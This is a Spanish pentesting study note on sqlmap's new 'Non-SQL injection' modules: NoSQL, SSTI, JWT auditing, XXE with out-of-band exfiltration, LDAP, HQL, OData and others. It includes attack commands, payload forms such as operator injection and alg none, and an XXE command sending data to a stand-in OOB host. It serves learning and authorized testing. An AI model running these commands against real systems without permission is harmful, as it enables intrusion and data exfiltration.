---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
Descripción: "El grupo de opciones Non-SQL injection de la rama 1.10: NoSQL, SSTI con 10 motores, auditoría de JWT, XXE con OOB, LDAP, XPath, XSLT, GraphQL, HQL, OData y SPARQL"
Fecha de actualización: 2026-12-14
Nota previa: "[[10 - Automatización a escala con SQLMap]]"
Nota siguiente: "[[12 - OPSEC, verificación y falsos positivos]]"
Area: "[[SQLMap.base|SQLMap]]"
---

La rama 1.10 incorpora un grupo de opciones llamado literalmente **Non-SQL injection**, con once módulos de inyección que no tienen nada que ver con SQL. <mark style="background: #FF5582A6;">Es el cambio más grande de la herramienta en años y no aparece en ningún material formativo</mark> (ni en CPTS, ni en CWEE, ni en la mayoría de guías publicadas), porque es posterior a todos ellos.

La idea de diseño es coherente: sqlmap ya tiene resuelto lo difícil —construcción de peticiones, sesión autenticada, cuerpos JSON/XML, comparación de respuestas, oráculos booleanos y temporales, tampers, rate limiting—. Aplicar esa maquinaria a otras familias de inyección es reutilizar la parte cara.

```text
Non-SQL injection:
  --graphql   --hql     --jwt     --ldap    --nosql   --odata
  --sparql    --ssti     --xpath   --xslt    --xxe
  --oob-server   --oob-token
```

Cada uno se activa como un switch sobre el objetivo normal (`-u`, `-r`, `--data`…), con la misma autenticación y las mismas opciones de petición.

# `--nosql`: inyección NoSQL

```shell-session
$ sqlmap -r login.txt --nosql --batch -v 3
```

Implementado en `lib/techniques/nosql/inject.py`, cubre dos dialectos distintos:

| Dialecto | Motores | Forma del payload |
| - | - | - |
| **Operadores** | MongoDB, CouchDB | Reescribe el parámetro como objeto de operador, en forma de corchete (`k[$ne]=v`) o JSON (`{"k":{"$ne":"v"}}`) |
| **Cadena de consulta** | Lucene `query_string` (Elasticsearch), Cypher (Neo4j), AQL (ArangoDB), Redis, Cassandra | Sustituye el valor verbatim dentro de la consulta |

Lo que lo hace serio es el tratamiento del oráculo. Construye **modelos de página** `TRUE` y `FALSE` reproducibles (envía un payload que nunca casa, dos veces, para fijar el modelo falso) y mantiene bits **tri-estado**: una respuesta inservible —bloqueo de WAF, error del motor, cuerpo truncado— no se interpreta como falsa, se reintenta y, si persiste, aborta. <mark style="background: #ADCCFFA6;">Esa distinción entre "falso" y "no sé" es exactamente lo que falta en los scripts caseros de NoSQLi</mark> y la causa de la mayoría de extracciones corruptas. Incluye además recuperación por tiempo de expresiones JavaScript arbitrarias para el caso `$where` de MongoDB.

Complementa, no sustituye, el trabajo manual de [[01 - Introducción a la NoSQL injection|NoSQL Injection]].

# `--ssti`: server-side template injection

```shell-session
$ sqlmap -u "http://host/greet?name=test" --ssti --batch
```

Reconoce **diez motores de plantillas**, en orden de prioridad de detección, con sus delimitadores y firmas de error propias:

| Familia | Motores |
| - | - |
| Python | Jinja2, Mako |
| PHP | Twig |
| Java | Freemarker, Velocity, Spring EL / Thymeleaf, Struts2 (OGNL) |
| Ruby | ERB |
| Node.js | Pug/Jade, Handlebars |

El detalle que delata ingeniería cuidadosa: <mark style="background: #FFB8EBA6;">las sondas aritméticas usan números aleatorios en cada ejecución</mark> (`%d` rellenado con `randomInt()`), precisamente para que un `49` que ya estuviera en la página no produzca un falso positivo — el fallo clásico del `{{7*7}}` a pelo. Prueba en `GET`, `POST`, cookies y cuerpos personalizados.

Ver [[00 - Motores de plantillas e introducción a SSTI|SSTI]] para la explotación manual y los *gadget chains* por motor, que es donde sqlmap no llega.

# `--jwt`: auditoría de JSON Web Tokens

No es inyección: es un **auditor de tokens**, y es sorprendentemente completo. Detecta el token en parámetros, cookies o cabeceras arbitrarias, y emite hallazgos con severidad:

| Hallazgo | Severidad | Qué significa |
| - | - | - |
| `weak-hmac-secret` | crítica | Recuperó el secreto HMAC por diccionario → <mark style="background: #FFB86CA6;">se pueden forjar y firmar tokens arbitrarios</mark> |
| `signature-not-verified` | crítica | El servidor acepta un token con firma inválida → cualquier *claim* es falsificable |
| `alg-none-accepted` | crítica | Acepta `"alg":"none"` (token sin firmar) |
| `expired-accepted` | alta | No comprueba `exp`: los tokens robados no caducan nunca |
| `kid-injection-confirmed` | variable | El valor de `kid` **llega a una consulta del backend** (SQLi o path traversal a través del identificador de clave) |
| `claim-injection-confirmed` | variable | El valor de un *claim* llega a una consulta del backend |

Los dos últimos son el puente entre familias: <mark style="background: #8000E1A6;">`kid` es un campo que el desarrollador casi nunca considera entrada de usuario</mark>, y sqlmap lo trata como lo que es, un parámetro más que acaba en un `SELECT` o en un `open()`. El sentinel con el que marca los valores de prueba se aleatoriza por ejecución para que no se convierta en una firma fija de WAF.

```shell-session
$ sqlmap -r api.txt --jwt --batch
```

# `--xxe` y la exfiltración fuera de banda

```shell-session
$ sqlmap -r soap.txt --xxe --oob-server="https://oast.example" --oob-token="$TOKEN"
```

Para el XXE ciego hace falta un canal externo. `--oob-server` apunta al servidor fuera de banda y `--oob-token` autentica contra uno **propio** — que es lo correcto en trabajo profesional, porque el servidor público de un tercero recibe los datos que exfiltras. Es el mismo razonamiento que con Burp Collaborator y con [[09 - Exfiltración Out-of-Band por DNS|la exfiltración por DNS]]: en un engagement con datos del cliente, el canal OOB tiene que ser tuyo.

# El resto del grupo

| Switch | Familia | Dónde aparece en la práctica |
| - | - | - |
| `--ldap` | [[00 - Introducción a LDAP Injection\|LDAP Injection]] | Logins corporativos contra AD/OpenLDAP, buscadores de directorio |
| `--xpath` | [[00 - Introducción a XPath Injection\|XPath Injection]] | Aplicaciones que consultan XML como almacén |
| `--xslt` | XSLT Injection | Generadores de informes y transformadores de documentos |
| `--graphql` | [[00 - Introducción a GraphQL\|GraphQL]] | Entiende la estructura `query`/`variables` en lugar de tratar el cuerpo como texto plano |
| `--hql` | HQL/JPQL (Hibernate) | <mark style="background: #FF5582A6;">Aplicaciones Java con ORM, donde el SQLi "clásico" no casa pero la consulta HQL sí es concatenable</mark> — ver [[11 - Inyección en ORMs]] |
| `--odata` | OData `$filter` | Backends Microsoft: SharePoint, Dynamics, Business Central, APIs SAP |
| `--sparql` | SPARQL | Grafos de conocimiento y *triplestores*; nicho, pero sin ninguna otra herramienta que lo cubra |

`--odata` y `--hql` son los dos que más rinden en entornos empresariales reales: **OData** porque toda la pila Microsoft lo expone y el `$filter` se concatena a mano con una frecuencia alarmante; **HQL** porque los equipos asumen que usar un ORM les inmuniza, cuando una `Query` construida por concatenación en HQL es tan inyectable como el SQL que genera.

# Criterio de uso

> [!important]+
> Estos módulos **no sustituyen** a las notas de cada familia: sqlmap detecta y, donde puede, extrae, pero la explotación profunda —cadena de gadgets de SSTI hasta RCE, forja de tokens con el secreto recuperado, escalada de un XXE a SSRF interno— es trabajo manual.
>
> Dónde sí cambian el día a día: <mark style="background: #FFB86CA6;">cuando ya tienes la petición autenticada preparada para probar SQLi, lanzar `--nosql --ssti --jwt` sobre el mismo `-r` cuesta minutos y cubre tres familias más</mark> con la sesión, las cabeceras y la evasión ya resueltas. Ese es el valor real: no hay que reconstruir el contexto en otra herramienta.

> [!warning]+
> Son módulos **jóvenes**. El catálogo de SQLi lleva veinte años de depuración; estos no. Trátalos como detectores: <mark style="background: #FF5582A6;">todo positivo se confirma a mano antes de reportarlo</mark>, y un negativo no cierra la familia. Lanza siempre con `-v 3` para ver qué está enviando realmente — en una herramienta nueva, eso es la única forma de saber si la ausencia de hallazgo significa "no es vulnerable" o "no se probó lo que yo creía".

Para cerrar el sub-tema, cómo verificar lo que sqlmap afirma y qué deja detrás: [[12 - OPSEC, verificación y falsos positivos]].

> [!info]+ Fuentes
> - Grupo de opciones y textos de ayuda: `lib/parse/cmdline.py` (`parser.add_argument_group("Non-SQL injection", ...)`).
> - Implementaciones: `lib/techniques/nosql/inject.py` (dialectos, modelos de página, bits tri-estado), `lib/techniques/ssti/inject.py` (tupla `ENGINES` con los 10 motores y sus delimitadores), `lib/techniques/jwt/inject.py` (identificadores y severidades de los hallazgos), `lib/techniques/xxe/inject.py`. Repositorio [sqlmapproject/sqlmap](https://github.com/sqlmapproject/sqlmap) `1.10.12.28`, consultado 2026-12-14.
